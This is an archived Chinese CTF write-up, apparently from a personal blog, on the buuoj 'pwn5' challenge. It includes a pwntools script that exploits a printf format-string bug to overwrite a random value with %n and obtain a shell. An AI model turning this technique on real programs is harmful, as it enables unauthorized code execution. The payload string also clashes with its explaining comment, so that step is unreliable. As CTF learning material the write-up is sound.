---
title: buuoj - 第五空间2019 决赛
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/19/pwn5
published_at: '2023-09-19'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:1998a183f5eecb10ae6d2989cb2fe7185b2d2f9744c7f0873d432436ce6eda5c
---

> **原文标题**：buuoj - 第五空间2019 决赛
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/19/pwn5>
> **发布日期**：2023-09-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

From buuoj.

## 文件分析

下载`pwn`，NX on, PIE on, RELRO partial
ghidra分析为32位程序

## 解题思路

找到main函数后，发现输入username和passwd，并且存在后门：当passwd==randint时，打开sh，其中randint从文件读入为随机数
由于读入的username和passwd长度等于其数组长度，无法考虑 **栈溢出** ，转而考虑对`atoi()`的利用

> Day 2

由于username在函数`printf`中，因此应当考虑格式化字符串漏洞将指定数值注入`randint`

## EXPLOIT

经过gdb调试可知，变量`username`所在地址比printf第一个参数的地址高0x28，即10个DWORD
构造以下exp：

```iseeu
from pwn import *
sh = process('pwn5')

# 静态变量randint的地址为0x0804c044
sh.sendline(b'aa$12%nx' + p32(0x0804c044))
# arg10: 'aa$1', arg11: '2%nx', arg12: 0x0804c044
#即将2（成功打印aa 2个字符）写入randint中

sh.sendline(b'2')
sh.interactive()
#输入cat flag取得flag

sh.close()
```

Done.
